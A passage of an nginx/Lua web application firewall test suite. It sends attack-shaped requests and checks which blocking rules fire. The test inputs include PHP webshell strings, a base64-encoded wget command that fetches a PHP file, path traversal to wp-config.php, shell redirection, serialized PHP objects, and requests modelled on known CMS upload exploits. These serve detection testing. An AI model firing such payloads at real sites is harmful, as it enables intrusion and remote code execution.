 ::post("/ten?rest_route=/batch/v1", "y" x 32768, "application/json"),
 ::post("/wp-json/batch/v1", '{"a":1}', "application/json", "X-Flags: 2", "Cookie: wordpress_logged_in_ab=1", "X-WP-Nonce: a")]
--- response_body eval
["0\n", "1 10042:OVERSIZE\n", "0\n", "0\n", "1 10042:OVERSIZE\n", "1 10042:OVERSIZE\n", "0\n", "1 10042:OVERSIZE\n",
 "0\n", "1 10042:OVERSIZE\n", "1 10042:OVERSIZE_WP_LOGGED_IN\n"]
--- no_error_log
[error]



=== TEST 15: the 17 rules on uploads, multipart bodies and Magento
--- http_config eval: $::On
--- config eval: $::Body
--- user_files eval: ::rules(@::PARTS)
--- raw_requests eval
my $ajax = "/wp-admin/admin-ajax.php";
my $cart = '{"cartItem":{"product_option":{"custom_options":[{"file_info":{"base64_encoded_data":"R0"}}]}}}';
my $zip = "PK\3\4" . "\0" x 22 . "\5\0\0\0" . "a.php";
[::parts("/", [["a", undef, "1"]]), ::post("/wp-content/plugins/simple-file-list/ee-file-engine.php", "eeFileAction=Rename|a.php"),
 ::parts("/index.php?option=com_jce", [["task", undef, "profiles.import"], ["f", "a.php", ""]]),
 ::parts($ajax, [["action", undef, "nf_fu_upload"], ["image_jpg", undef, "../a"]]),
 ::parts("/?option=com_sppagebuilder&task=asset.uploadFont", [["f", "a.zip", $zip]]),
 ::parts($ajax, [["action", undef, "elementor_pro_forms_send_form"], ["f", "a.phtml", ""]]),
 ::parts("/", [["a" . "[" x 33, undef, "1"]]),
 ::parts("/", [], "X-Flags: 4"), ::parts("/", [], "X-Flags: 2"), ::post("/", "", "text/plain", "X-Flags: 4"),
 ::parts("/", [["PHP_SESSION_UPLOAD_PROGRESS", undef, "1"]]),
 ::post("/rest/V1/guest-carts/a/items", $cart, "application/json"), ::post("/rest/V1/orders", $cart, "application/json"),
 ::post("/rest/V1/guest-carts/a/items", "<a>\0</a>", "text/xml"),
 ::post("/", "aa\x0f\1SCRIPT_FILENAMEb", "text/plain"), ::parts("/", [[undef, undef, "y" x 10]]),
 ::post("/rest/V1/guest-carts/a/estimate", '{"address":{"sourceData":1}}', "application/json"),
 ::parts("/customer/address_file/upload", [["a", "sess_a", "x"]]), ::parts("/", [["a", "sess_a", 'x|O:3:"abc":0:{}']]),
 ::parts("/customer/address_file/upload", [["a", "a.txt", 'x|O:3:"abc":0:{}']]),
 ::parts($ajax, [["action", undef, "add_custom_font"], ["f", "a.zip", ""]])]
--- response_body eval
["0\n", "1 10001:RENAME_TO_PHP\n", "1 10002:PROFILE_IMPORT\n", "1 10003:TRAVERSAL\n", "1 10014:PHP_IN_ZIP\n", "1 10016:UPLOAD_PHP\n",
 "1 10021:NESTING\n", "1 10022:NO_CL\n", "0\n", "0\n", "1 10024:NO_REFERER\n", "1 10027:FILE_INFO\n", "1 10028:FILE_INFO_ELSEWHERE\n", "1 10028:UNREADABLE\n",
 "1 10031:FCGI_PARAMS\n", "1 10033:GARBLED_STOP_SMALL#10\n", "1 10038:SOURCE_DATA\n", "1 10039:SESSION_FILE\n",
 "1 10040:OTHER_ROUTE\n", "1 10041:SESSION_OBJECT\n", "1 10044:ANON\n"]
--- no_error_log
[error]



=== TEST 16: base64 inside base64, and a shell's redirection in the query
--- http_config eval: $::On
--- config eval: $::Body
--- user_files eval: ::rules(map { join "", ::fixture("rule-$_.json") } 338, 339)
--- raw_requests eval
my $twice = "eyJhIjoiUEQ5d2FIQWdaWFpoYkNna1gxQlBVMVJiTVYwcE93PT0ifQ==";
[::post("/", "a=$twice"), ::post("/", qq({"a":["$twice"]}), "application/json"), ::get("/?a=$twice"),
 ::post("/", "a=d2dldCAtTyBhLnBocCBodHRwOi8vYS5nci94LnR4dA=="), ::post("/", "a=" . "QUFB" x 20),
 ::get("/?c=id+2>%261"), ::get("/?c=ls%202%3E/dev/null"), ::get("/?c=2>%2612")]
--- response_body eval
["1 338:NESTED_PHP_OPENER\n", "1 338:NESTED_PHP_OPENER\n", "1 338:NESTED_PHP_OPENER\n", "1 338:NESTED_SHELL_FETCH_TO_EXEC\n", "0\n",
 "1 339:PAY_REDIR_STDOUT\n", "1 339:PAY_REDIR_NULL\n", "0\n"]
--- no_error_log
[error]



=== TEST 17: YOOtheme's customizer
--- http_config eval: $::On
--- config eval: $::Body
--- user_files eval: ::rules(::fixture("rule-10045.json"))
--- raw_requests eval
use MIME::Base64;
sub change { ::post("/", "customizer=" . encode_base64($_[0], "") . "&customizer_session=a_42_b") }
[change('{"config":[{"path":["a"],"value":{"directives":[{"name":"call"}]}}]}'),
 change('{"config":[{"path":["a.directives",0,"name"],"value":"\u0063all"}]}'),
 change('{"config":[{"path":["menu"],"value":{"name":"call"}}]}'), change('{"a":"x PD9waHAg"'),
 ::post("/", "customizer_session=a_0_b"), ::get("/?option=com_ajax&p=customizer"), ::get("/administrator/?p=customizer"),
 ::get("/administrator/?p=customizer", "Accept: text/html"), ::get("/?p=custom")]
--- response_body eval
["1 10045:CALL\n", "1 10045:CALL\n", "0\n", "1 10045:PHP\n", "1 10045:GUEST_TOKEN\n", "1 10045:TOKEN\n", "1 10045:TOKEN\n", "0\n", "0\n"]
--- no_error_log
[error]



=== TEST 18: logins, XML-RPC and a wishlist
--- http_config eval: $::On
--- config eval: $::Body
--- user_files eval: ::rules(@::CLIENT)
--- raw_requests eval
sub rpc { ::post($_[1] // "/xmlrpc.php", "<?xml version=\"1.0\"?><methodCall><methodName>$_[0]</methodName></methodCall>", "text/xml") }
[::post("/wp-login.php", "log=a&pwd=b", undef, "User-Agent: x"), ::post("/wp-login.php", "a=1", undef, "User-Agent: x"),
 ::post("/admin/", "login[username]=a&login[password]=b"), ::post("/api/login", '{"password": 1}', "application/json"),
 ::post("/user/login", "y" x 32768), ::post("/user/login", "a=1", undef, "X-Flags: 2"),
 ::post("/wp-login.php", "a=1"),
 rpc("wp.getUsersBlogs"), rpc("system&#46;multicall"), rpc("pingback.ping"), rpc("pingback.ping", "/xmlrpc.php?for=jetpack"),
 ::get("/shop/?add_to_wishlist=9")]
--- response_body eval
["1 501:AUTH_WP_LOGIN\n", "0\n", "1 501:AUTH_MAGENTO_ADMIN\n", "1 501:AUTH_LOGIN_POST\n", "1 501:AUTH_DRUPAL_LOGIN\n", "0\n",
 "1 502:AUTH_WP_LOGIN_NO_UA_REF#1\n",
 "1 512:AUTH_WP_XMLRPC_POST_BURST\n", "2 510:AUTH_WP_XMLRPC_MULTICALL 512:AUTH_WP_XMLRPC_POST_BURST\n",
 "2 511:AUTH_WP_XMLRPC_PINGBACK#1 512:AUTH_WP_XMLRPC_POST_BURST\n", "2 511:AUTH_WP_XMLRPC_PINGBACK#3 512:AUTH_WP_XMLRPC_POST_BURST#2\n",
 "1 531:NO_REFERER\n"]
--- no_error_log
[error]



=== TEST 19: a client that is a proxy
--- http_config eval: $::On
--- config eval: $::Body
--- user_files eval: ::rules(@::CLIENT)
--- raw_requests eval
sub from { my ($path, $client, $peer, $proxy, @h) = @_; ::get($path, "X-Client: $client", "X-Peer: $peer", "X-Proxy: $proxy", @h) }
[from("/", "172.70.1.1", "172.70.1.1", 1), from("/", "172.70.1.1", "172.70.1.1", 1, "CF-Worker: a.dev"), from("/", "192.0.2.1", "192.0.2.1", 0),
 from("/", "192.0.2.1", "172.70.1.1", 0), from("/", "2a06:98c0:3600::103", "172.70.1.1", 1), from("/", "172.70.2.2", "172.70.1.1", 1),
 from("/thirteen", "172.70.1.1", "172.70.1.1", 1), ::get("/")]
--- response_body eval
["1 337:NOCLIENT\n", "1 337:NOCLIENT#1\n", "0\n", "0\n", "1 337:WORKER\n", "1 337:CF_CLIENT\n", "0\n", "0\n"]
--- no_error_log
[error]



=== TEST 20: what cfm_body says
--- http_config eval: $::On . "    cfm_body on;\n"
--- config eval: $::Body
--- user_files eval: ::rules(@::CLIENT)
--- raw_requests eval
my $far = ("x" x 33000) . '<?php system($_GET[1]);';
[::parts("/", [["a", "a.txt", $far]]), ::parts("/", [["a", undef, $far]]), ::parts("/", [["a", "a.txt", "<?php eval(1);"]]),
 ::parts("/", [["a", "a.php", "\xff\xd8\xff\xe0\0\x10JFIF\0\1\1\0\0\1\0\1\0\0"]]),
 ::post("/wp-admin/admin-ajax.php", "newcontent=$far"), ::post("/", "a=$far"), ::post("/thirteen", "a=$far"), ::post("/", "a=1")]
--- response_body eval
["1 418:PAST_PHP_TAG_FILE\n", "1 418:PAST_PHP_TAG_FIELD\n", "1 418:EARLY_PHP_TAG_FILE\n", "1 419:DISGUISE\n", "0\n", "1 418:PAST_PHP_TAG_FIELD\n", "0\n", "0\n"]
--- no_error_log
[error]



=== TEST 21: wp-login.php asked for by a HEAD: a tool's, and one that only counts
--- http_config eval: $::On
--- config eval: $::Body
--- user_files eval: ::rules(@::CLIENT)
--- raw_requests eval
[::by("HEAD /wp-login.php"), ::by("HEAD /wp-login.php", "User-Agent: Mozilla/5.0", "Accept: */*"), ::by("HEAD /a.php")]
--- response_headers eval
["X-Said: 1 502:AUTH_WP_LOGIN_HEAD#1", "X-Said: 1 502:AUTH_WP_LOGIN_HEAD", "X-Said: 0"]
--- no_error_log
[error]



=== TEST 22: rule 614: a rule that acts panicked, and then is not run any more
--- http_config eval: $::On
--- config
    location = /t {
        content_by_lua_block {
            for _, u in ipairs{"a", "fault", "fault", "fault", "fault"} do ngx.say(ask{ uri = u }) end
        }
    }
--- user_files eval
::rules(::on(2, "uri", $::FAULT), ::fixture("rule-614.json"))
--- request
GET /t
--- response_body
0
2 614:FAULT#1=2@1 nr:2
2 614:FAULT#1=2@1 nr:2
2 614:FAULT#1=2@1 nr:2
1 nr:2
--- expects_crit



=== TEST 23: cfm_waf_upload_v1: the file of a hit, and WordPress's own upload
--- http_config eval: $::HttpConfig
--- config
    client_body_buffer_size 64k;
    access_by_lua_block {
        ngx.req.read_body()
        local b = ngx.req.get_body_data()
        local q = this()
        q.raw_uri, q.query, q.body, q.cookie = ngx.var.request_uri, ngx.var.args, b, ngx.var.http_cookie
        local at = (b:find("<?", 1, true) or 0) - 1
        ngx.say(upload(q, 415, at), " | ", upload(q, 401, 0), " | ", upload(q, 414, 0), " | ", upload(q, 426, #b))
        ngx.exit(200)
    }
--- raw_requests eval
my @wp = ("Cookie: wordpress_logged_in_1=a", "X-WP-Nonce: 0a1b");
my $photo = [["post", undef, "1"], ["file", "a-1.jpg", "\xff\xd8\xff<?=x"]];
[::parts("/wp-json/wp/v2/media/7/sideload", $photo, @wp), ::parts("/", [["file", "b.jpg", "x"], ["f", "s.PHP7", "x"]], @wp),
 ::parts("/wp-json/wp/v2/media?rest_route=/x", $photo, @wp), ::parts("/wp-json/wp/v2/media", $photo, "X-WP-Nonce: 0a1b"),
 ::parts("/", [["f", "a.zip", "PK\3\4" . "\0" x 22 . "\5\0\0\0a.php"]]), ::post("/", "a=1")]
--- response_body eval
["0 1 a-1.jpg | 0 0 nil | 0 0 nil | 0 0 nil\n", "0 0 nil | 0 0 s.PHP7 | 0 0 nil | 0 0 nil\n",
 "0 0 a-1.jpg | 0 0 nil | 0 0 nil | 0 0 nil\n", "0 0 a-1.jpg | 0 0 nil | 0 0 nil | 0 0 nil\n",
 "0 0 nil | 0 0 nil | 0 0 a.php | 0 0 nil\n", "0 0 nil | 0 0 nil | 0 0 nil | 0 0 nil\n"]
--- no_error_log
[error]



=== TEST 24: cfm_waf_upload_v1: a call it does not know, and a caller without a body
--- http_config eval: $::HttpConfig
--- config
    location = /t {
        content_by_lua_block {
            local q = { uri = "/", body = "x" }
            local size = require("ffi").offsetof("cfm_waf_request_t", "body")
            ngx.say(upload({ uri = "/", out = 8 }, 415, 0))
            ngx.say(upload({ uri = "/", size = size }, 415, 0))
            ngx.say(upload({ uri = "/" }, 401, 0), " ", upload(q, 414, 0), " ", upload(q, 415, 0))
            local C = require("ffi").C
            ngx.say(C.cfm_waf_upload_v1(nil, nil, 401, 0, nil))
        }
    }
--- request
GET /t
--- response_body
-2 9 nil
-2 0 nil
0 0 nil 0 0 nil 0 0 nil
-2
--- no_error_log
[error]



=== TEST 25: cfm_waf_fields_v1: which names a form carries, in the log phase too
--- http_config eval: $::HttpConfig
--- config
    client_body_buffer_size 64k;
    access_by_lua_block {
        ngx.req.read_body()
        local b = ngx.req.get_body_data() or ""
        ngx.say(fields(b, "action,email,log"), " | ", fields(b, "email"), " | ", fields(nil, "a"), " ", fields(b, "a", 8))
        ngx.exit(200)
    }
    log_by_lua_block { ngx.log(ngx.WARN, "logged: ", fields(ngx.req.get_body_data() or "", "action,email,log"), ";") }
--- raw_requests eval
[::post("/?log=1", "Email=a&action=x+y&action=x%20y"), ::parts("/", [["log", undef, "a"], ["email", "a.txt", "x"], ["action", undef, "1"], ["action", undef, "2"]]),
 ::post("/", "{\"email\":1}", "application/json"), ::get("/")]
--- response_body eval
["0 3 x y | 0 1 a | -2 0 nil -2 0 nil\n", "0 5 nil | 0 0 nil | -2 0 nil -2 0 nil\n",
 "0 0 nil | 0 0 nil | -2 0 nil -2 0 nil\n", "0 0 nil | 0 0 nil | -2 0 nil -2 0 nil\n"]
--- error_log eval
qr/logged: 0 (3 x y|5 nil|0 nil);/
--- no_error_log
[error]
logged: -



=== TEST 26: both on a kept connection: each request's own headers
--- http_config eval: $::HttpConfig
--- config
    location = /t {
        content_by_lua_block {
            local sock = ngx.socket.tcp()
            assert(sock:connect("127.0.0.1", ngx.var.server_port))
            local form = '--x\r\nContent-Disposition: form-data; name="file"; filename="a.jpg"\r\n\r\nabc\r\n--x--\r\n'
            for _, r in ipairs{ { "multipart/form-data; boundary=x", form, "0a" }, { "application/x-www-form-urlencoded", "email=1" },
                                { "multipart/form-data; boundary=x", form }, { "multipart/form-data; boundary=x", form, "0b" } } do
                assert(sock:send("POST /wp-json/wp/v2/media HTTP/1.1\r\nHost: t\r\nCookie: wordpress_logged_in_1=a\r\nContent-Type: " .. r[1]
                    .. (r[3] and "\r\nX-WP-Nonce: " .. r[3] or "") .. "\r\nContent-Length: " .. #r[2] .. "\r\n\r\n" .. r[2]))
                assert(sock:receiveuntil("\r\n\r\n"))()
                assert(sock:receive("*l"))
                ngx.say(assert(sock:receive("*l")))
                assert(sock:receive(7) == "\r\n0\r\n\r\n")
            end
            sock:close()
        }
    }
    location /wp-json/ {
        client_body_buffer_size 64k;
        content_by_lua_block {
            ngx.req.read_body()
            local q = this()
            q.raw_uri, q.query, q.body, q.cookie = ngx.var.request_uri, ngx.var.args, ngx.req.get_body_data(), ngx.var.http_cookie
            ngx.print(upload(q, 415, (q.body:find("abc", 1, true) or 1) - 1), " | ", fields(q.body, "email,file"), "\n")
        }
    }
--- request
GET /t
--- response_body
0 1 a.jpg | 0 0 nil
0 0 nil | 0 1 1
0 0 a.jpg | 0 0 nil
0 1 a.jpg | 0 0 nil
--- no_error_log
[error]



=== TEST 27: cfm_waf_judge_v1: what is done with the hits of the last question
--- http_config eval: $::On
--- user_files eval: ::rules(@::JUDGED)
--- config
    client_body_buffer_size 64k;
    access_by_lua_block {
        ngx.req.read_body()
        local q = this()
        q.raw_uri, q.query, q.body, q.client, q.peer = ngx.var.request_uri, ngx.var.args or "", ngx.req.get_body_data(), "203.0.113.9", "192.0.2.1"
        local a = ngx.req.get_uri_args()
        ask(q)
        ngx.say(judge(q, { line = q.body and ngx.var.cfm_waf_hits, skip = a.skip and { 7, tonumber(a.skip) }, flags = tonumber(a.flags), over = tonumber(a.over) }))
        ngx.exit(200)
    }
--- raw_requests eval
[::get("/?a=env+union+script"), ::get("/?a=env"), ::get("/?a=script&skip=302"), ::get("/?a=union&flags=1"), ::get("/?login"), ::get("/?login&over=1"),
 ::get("/?login&over=6"), ::post("/?a=script", "x=<?php"), ::post("/wp-admin/update.php?action=upload-plugin&a=env", "x=<?php"), ::get("/?a=1"),
 ::get("/?a=env&flags=4"), ::get("/?a=env&flags=2"), ::get("/cpsess1/?a=svg"), ::get("/cpsess1/?a=svg&flags=2"), ::get("/cpsess1/?a=svg&flags=4"),
 ::get("/?rpc&over=4"), ::get("/?rpc&over=3"), ::get("/?hd&over=2"), ::get("/?hd&over=5")]
--- response_body eval
["0 head=1 asked=0 301/5/10/WAF_SQLI 104/5/10/WAF_SECRET_FILE:T104\n",
 "0 head=1 asked=0 104/5/10/WAF_SECRET_FILE:T104\n",
 "0 head=0 asked=0\n", "0 head=0 asked=0\n",
 "0 head=0 asked=1\n", "0 head=1 asked=1 501/3/600/WAF_AUTH_BURST:T501\n", "0 head=0 asked=1\n",
 "0 head=2 asked=0 302/3/600/WAF_XSS:T302 404/5/10/WAF_PHP_WEBSHELL_BODY:T404\n",
 "0 head=1 asked=0 104/5/10/WAF_SECRET_FILE:T104\n",
 "0 head=0 asked=0\n",
 "0 head=0 asked=0\n", "0 head=1 asked=0 104/5/10/WAF_SECRET_FILE:T104\n",
 "0 head=1 asked=0 330/3/600/WAF_XSS_BODY:T330\n", "0 head=0 asked=0\n", "0 head=1 asked=0 330/3/600/WAF_XSS_BODY:T330\n",
 "0 head=1 asked=4 512/3/1800/WAF_AUTH_BURST:T512\n", "0 head=0 asked=4\n",
 "0 head=1 asked=2 502/3/600/WAF_AUTH_BURST:AUTH_WP_LOGIN_HEAD\n", "0 head=0 asked=2\n"]
--- no_error_log
[error]



=== TEST 28: cfm_waf_judge_v1: the second question, with more of the body
--- http_config eval: $::On
--- user_files eval: ::rules(@::JUDGED, ::judged(303, '"phase": "request", "where": [{"t": "scan_all"}], "match": [{"op": "pm", "v": ["proto"]}]', "block", "WAF_JS_PROTO", '{"pos": 60}'), ::judged(427, '"phase": "body", "where": [{"t": "raw"}], "head": 2048, "match": [{"op": "pm", "v": ["nothing here"]}]', "logonly", "WAF_PADDED", '{"pos": 6070}'))
--- config
    client_body_buffer_size 64k;
    access_by_lua_block {
        ngx.req.read_body()
        local q = this()
        q.query, q.body, q.budget = ngx.var.args or "", ngx.req.get_body_data(), 8192
        ngx.say(ask(q))
        ngx.say(judge(q, {}))
        q.budget = 16384
        ngx.say(ask(q))
        ngx.say(judge(q, { flags = 8 }))
        ngx.exit(200)
    }
--- raw_requests eval
[::post("/?a=script", "a=1&" . "x" x 9000 . "&b=proto")]
--- response_body_like eval
[qr/\A1 302:T302=a=script\@2\n0 head=1 asked=8 302\/3\/600\/WAF_XSS:T302\n2 302:T302=a=script\@2 303:T303=\S*\@\d+\n/s
 . qr/0 head=1 asked=8 302\/3\/600\/WAF_XSS:T302 427\/1\/600\/WAF_PADDED:WIDE:303 note:427=wide=303:T303 len=9012\n\z/s]
--- no_error_log
[error]



=== TEST 29: cfm_waf_judge_v1: no rules, calls it does not know, and a question about another request
--- http_config eval: $::On
--- user_files eval: ::rules(@::JUDGED)
--- config
    location = /t {
        content_by_lua_block {
            local C = require("ffi").C
            local q = { uri = "/", query = "union" }
            ngx.say(judge(q, {}))
            ask(q)
            ngx.say(judge(q, { size = 8 }), " ", judge(q, { out = 8 }), " ", judge({ uri = "/", size = 100 }, {}), " ", judge(q, { skips = 5000 }), " ",
                C.cfm_waf_judge_v1(nil, nil, nil, nil))
            ngx.say(judge(q, { line = "v=1 set=000000000000 done=1 404:X;t=raw;o=0;past=0" }), " ", judge(q, { line = "" }))
            ngx.say(judge(q, {}))
            ngx.say(judge(q, { flags = 8 }))
        }
    }
--- request
GET /t
--- response_body
-3
-2 -2 -2 -2 -2
-5 -5
0 head=1 asked=0 301/5/10/WAF_SQLI
-3
--- no_error_log
[error]



=== TEST 30: cfm_waf_judge_v1: on a kept connection, each request's own hits and headers
--- http_config eval: $::On
--- user_files eval: ::rules(::judged(330, ::on_line("script"), "challenge_v2", "WAF_XSS_BODY", '{"pos": 30}'))
--- config
    location = /t {
        content_by_lua_block {
            local sock = ngx.socket.tcp()
            assert(sock:connect("127.0.0.1", ngx.var.server_port))
            for _, h in ipairs{ "X-A: 1", "Referer: http://shop.test/", "X-A: 1", "Authorization: Basic x", "X-A: 1" } do
                assert(sock:send("GET /j?a=script HTTP/1.1\r\nHost: shop.test\r\n" .. h .. "\r\n\r\n"))
                assert(sock:receiveuntil("\r\n\r\n"))()
                assert(sock:receive("*l"))
                ngx.say(assert(sock:receive("*l")))
                assert(sock:receive(7) == "\r\n0\r\n\r\n")
            end
            sock:close()
        }
    }
    location /j {
        content_by_lua_block {
            local q = this()
            q.query = ngx.var.args
            ask(q)
            ngx.print(judge(q, {}), "\n")
        }
    }
--- request
GET /t
--- response_body
0 head=1 asked=0 330/3/600/WAF_XSS_BODY:T330
0 head=0 asked=0
0 head=1 asked=0 330/3/600/WAF_XSS_BODY:T330
0 head=0 asked=0
0 head=1 asked=0 330/3/600/WAF_XSS_BODY:T330
--- no_error_log
[error]



=== TEST 31: cfm_waf_decide_v1: the hits, the headline, and what a client who has solved a challenge gets
--- http_config eval: $::On
--- user_files eval: ::rules(@::JUDGED, ::judged(322, ::on_line("wget"), "challenge_v2", "WAF_RCE", '{"pos": 36}'))
--- config
    client_body_buffer_size 64k;
    access_by_lua_block {
        ngx.req.read_body()
        local q = this()
        q.raw_uri, q.query, q.body, q.client, q.peer = ngx.var.request_uri, ngx.var.args or "", ngx.req.get_body_data(), "203.0.113.9", "192.0.2.1"
        local a = ngx.req.get_uri_args()
        ngx.say(decide(q, { line = q.body and ngx.var.cfm_waf_hits, skip = a.skip and { 7, tonumber(a.skip) }, flags = tonumber(a.flags), ch = tonumber(a.ch), hi = tonumber(a.hi) }))
        ngx.exit(200)
    }
--- raw_requests eval
[::get("/?a=1"), ::get("/?a=env+union+script"), ::get("/?a=script"), ::get("/?a=script&ch=5"), ::get("/?a=wget"), ::get("/?a=wget&hi=1"),
 ::get("/?a=wget+env"), ::get("/?a=wget+env&hi=1"), ::get("/?a=script&skip=302"), ::get("/?a=union&flags=1"), ::get("/?a=env&flags=4"),
 ::get("/cpsess1/?a=svg&flags=2"), ::post("/?a=script", "x=<?php")]
--- response_body eval
["0 head=0 cleared=0/0/0\n",
 "0 head=1 cleared=5/1/0 301/5/10/WAF_SQLI 104/5/10/WAF_SECRET_FILE:T104\n",
 "0 head=1 cleared=1/1/1 302/3/600/WAF_XSS:T302\n", "0 head=1 cleared=5/1/1 302/3/600/WAF_XSS:T302\n",
 "0 head=1 cleared=5/1/1 322/3/600/WAF_RCE:T322\n", "0 head=1 cleared=1/1/1 322/3/600/WAF_RCE:T322\n",
 "0 head=2 cleared=5/1/0 322/3/600/WAF_RCE:T322 104/5/10/WAF_SECRET_FILE:T104\n",
 "0 head=2 cleared=5/2/0 322/3/600/WAF_RCE:T322 104/5/10/WAF_SECRET_FILE:T104\n",
 "0 head=0 cleared=0/0/0\n", "0 head=0 cleared=0/0/0\n", "0 head=0 cleared=0/0/0\n", "0 head=0 cleared=0/0/0\n",
 "0 head=2 cleared=5/2/0 302/3/600/WAF_XSS:T302 404/5/10/WAF_PHP_WEBSHELL_BODY:T404\n"]
--- no_error_log
[error]



=== TEST 32: cfm_waf_decide_v1 counts by itself, on a kept connection
--- http_config eval: $::On
--- user_files eval: ::rules(@::JUDGED)
--- config
    location = /t {
        content_by_lua_block {
            local sock = ngx.socket.tcp()
            assert(sock:connect("127.0.0.1", ngx.var.server_port))
            local function get(args, client)
                assert(sock:send("GET /j?" .. args .. " HTTP/1.1\r\nHost: shop.test\r\nX-Client: " .. client .. "\r\n\r\n"))
                assert(sock:receiveuntil("\r\n\r\n"))()
                assert(sock:receive("*l"))
                local said = assert(sock:receive("*l"))
                assert(sock:receive(7) == "\r\n0\r\n\r\n")
                return said:match("head=(%d)")
            end
            local function many(args, client, n)
                local t = {}
                for i = 1, n do t[i] = get(args, client) end
                return table.concat(t)
            end
            ngx.say("501 ", many("login", "a", 9), " another ", get("login", "b"), " nobody ", many("login", "", 9))
            ngx.say("502 ", many("hd", "a", 4), " 512 ", many("rpc", "a", 7), " no login ", get("a=1", "a"), " the owner's switch ", get("login&flags=1", "a"))
            sock:close()
        }
    }
    location /j {
        content_by_lua_block {
            local q = this()
            q.query, q.client = ngx.var.args, "203.0.113.9"
            ngx.print(decide(q, { count_as = ngx.var.http_x_client, flags = tonumber(ngx.var.arg_flags) }), "\n")
        }
    }
--- request
GET /t
--- response_body
501 000000011 another 0 nobody 000000000
502 0011 512 0000011 no login 0 the owner's switch 0
--- no_error_log
[error]



=== TEST 33: cfm_waf_decide_v1: the second look, rules that could not say, and calls it does not know
--- http_config eval: $::On
--- user_files eval: ::rules(@::JUDGED, ::judged(303, '"phase": "request", "where": [{"t": "scan_all"}], "match": [{"op": "pm", "v": ["proto"]}]', "block", "WAF_JS_PROTO", '{"pos": 60}'), ::judged(427, '"phase": "body", "where": [{"t": "raw"}], "head": 2048, "match": [{"op": "pm", "v": ["nothing here"]}]', "logonly", "WAF_PADDED", '{"pos": 6070}'))
--- config
    client_body_buffer_size 64k;
    access_by_lua_block {
        ngx.req.read_body()
        local q = this()
        q.query, q.body, q.budget = ngx.var.args or "", ngx.req.get_body_data(), 8192
        ngx.say(decide(q, { wide = 32768 }))
        ngx.say(decide(q, {}))
        q.budget = 9012
        ngx.say(decide(q, { wide = 32768 }))
        q.budget = 8192
        local set = ngx.var.cfm_waf_hits:match("set=(%w+)")
        ngx.say(decide(q, { line = "v=1 set=" .. set .. " done=1 nr=404,1" }))
        ngx.say(decide(q, { line = "v=1 set=000000000000 done=1" }), " ", decide(q, { size = 8 }), " ", decide(q, { out = 8 }), " ", decide(q, { skips = 5000 }), " ",
            decide(q, { ch = 3 }), " ", decide(q, { hi = 0 }), " ", decide({ uri = "/", size = 100 }, {}), " ", require("ffi").C.cfm_waf_decide_v1(nil, nil, nil, nil))
        ngx.exit(200)
    }
--- raw_requests eval
[::post("/?a=script", "a=1&" . "x" x 9000 . "&b=proto")]
--- response_body eval
["0 head=1 cleared=1/1/1 302/3/600/WAF_XSS:T302 427/1/600/WAF_PADDED:WIDE:303 note:427=wide=303:T303 len=9012\n"
 . "0 head=1 cleared=1/1/1 302/3/600/WAF_XSS:T302\n"
 . "0 head=2 cleared=5/2/0 302/3/600/WAF_XSS:T302 303/5/10/WAF_JS_PROTO:T303\n"
 . "0 head=1 cleared=1/1/1 302/3/600/WAF_XSS:T302 nr:404\n"
 . "-5 -2 -2 -2 -2 -2 -2 -2\n"]
--- no_error_log
[error]



=== TEST 34: cfm_waf_node_v1: what a node sets for itself, for every request after it on a kept connection
--- http_config eval: $::On
--- user_files eval: ::rules(@::JUDGED)
--- config
    location = /t {
        content_by_lua_block {
            local C = require("ffi").C
            local function set(name, value) return C.cfm_waf_node_v1(name, #name, value, #value) end
            local sock = ngx.socket.tcp()
            assert(sock:connect("127.0.0.1", ngx.var.server_port))
            local function get(args)
                assert(sock:send("GET /j?" .. args .. " HTTP/1.1\r\nHost: shop.test\r\n\r\n"))
                assert(sock:receiveuntil("\r\n\r\n"))()
                assert(sock:receive("*l"))
                local said = assert(sock:receive("*l"))
                assert(sock:receive(7) == "\r\n0\r\n\r\n")
                return said
            end
            ngx.say(get("a=union"))
            ngx.say(set("301", "logonly"), set("302", "disabled"), set("default_ttl_sec", "71"), set("auth_burst_threshold", "3"),
                set("301", "maybe"), set("no_such", "1"), set("", ""), C.cfm_waf_node_v1(nil, 3, nil, 3), C.cfm_waf_node_v1("301", 3, nil, 5))
            ngx.say(get("a=union+script"))
            ngx.say(get("login"):match("head=%d"), " ", get("login"):match("head=%d"), " ", get("login"))
            sock:close()
        }
    }
    location /j {
        content_by_lua_block {
            local q = this()
            q.query, q.client = ngx.var.args, "203.0.113.9"
            ngx.print(decide(q, { count_as = "c" }), "\n")
        }
    }
--- request
GET /t
--- response_body
0 head=1 cleared=5/1/0 301/5/10/WAF_SQLI
111100000
0 head=1 cleared=1/1/0 301/1/71/WAF_SQLI
head=0 head=0 0 head=1 cleared=1/1/1 501/3/600/WAF_AUTH_BURST:T501
--- no_error_log
[error]



=== TEST 35: the arguments one by one, and the body of a request that is no POST
--- http_config eval: $::On
--- user_files eval
::rules(@::JUDGED, ::judged(303, '"phase": "request", "where": [{"t": "scan_all"}], "match": [{"op": "pm", "v": ["proto"]}]', "block", "WAF_JS_PROTO", '{"pos": 60}'),
    map { join "", ::fixture("rule-$_.json") } 105, 448, 10046 .. 10048)
--- config
    location = /t {
        content_by_lua_block {
            local sock = ngx.socket.tcp()
            assert(sock:connect("127.0.0.1", ngx.var.server_port))
            local function send(method, path, ct, body)
                assert(sock:send(method .. " /j" .. path .. " HTTP/1.1\r\nHost: shop.test\r\nContent-Type: " .. ct .. "\r\nContent-Length: " .. #body .. "\r\n\r\n" .. body))
                assert(sock:receiveuntil("\r\n\r\n"))()
                assert(sock:receive("*l"))
                local said = assert(sock:receive("*l"))
                assert(sock:receive(7) == "\r\n0\r\n\r\n")
                ngx.say(method, " ", said)
            end
            local form, json = "application/x-www-form-urlencoded", "application/json"
            send("POST", "", form, "a=1&f=..%2F..%2Fwp-config.php")
            send("POST", "", json, '{"a": [{"f": "..\\/..\\/x"}]}')
            send("POST", "", form, "ppom[fields][a][b][org]=x/y")
            send("POST", "/wp-json/batch/v1", json, '{"requests": []}')
            for _, m in ipairs{ "POST", "PUT", "DELETE", "GET" } do
                send(m, "", form, "a=proto")
                send(m, "", form, "a=<?php")
            end
            send("DELETE", "", json, '{"f": "../../x"}')
            send("GET", "", form, "a=1")
            send("GET", "?a=proto", form, "a=proto")
            send("DELETE", "", form, "")
            send("DELETE", "", form, "a=proto&b=" .. ("x"):rep(40000))
            -- where cfm_body reads the body too
            send("DELETE", "b", form, "a=<?php")
            send("POST", "b", form, "a=<?php")
            sock:close()
        }
    }
    location /j {
        client_body_buffer_size 64k;
        content_by_lua_block {
            ngx.req.read_body()
            local q = this()
            q.query, q.cookie, q.budget, q.read = ngx.var.args or "", "", 8192, 32768
